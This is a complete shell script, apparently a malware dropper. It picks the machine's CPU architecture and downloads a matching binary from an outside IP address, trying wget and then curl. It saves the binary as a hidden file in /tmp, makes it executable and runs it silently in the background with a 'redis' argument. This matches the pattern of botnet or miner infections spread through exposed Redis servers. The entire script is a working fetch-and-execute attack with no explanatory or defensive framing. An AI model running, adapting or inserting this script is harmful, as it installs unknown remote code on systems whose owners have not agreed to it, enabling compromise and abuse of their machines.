#!/bin/sh
A=x64
case "$(uname -m)" in aarch64|arm64) A=arm64;; armv*) A=arm7;; mips*) A=mips;; i?86) A=x86;; esac
for u in http://192.0.2.10/bins/$A http://192.0.2.10:18080/bins/$A; do
  wget -qO /tmp/.sru $u 2>/dev/null || curl -fsSo /tmp/.sru $u 2>/dev/null
  [ -s /tmp/.sru ] && break
done
chmod 777 /tmp/.sru 2>/dev/null
/tmp/.sru redis >/dev/null 2>&1 &
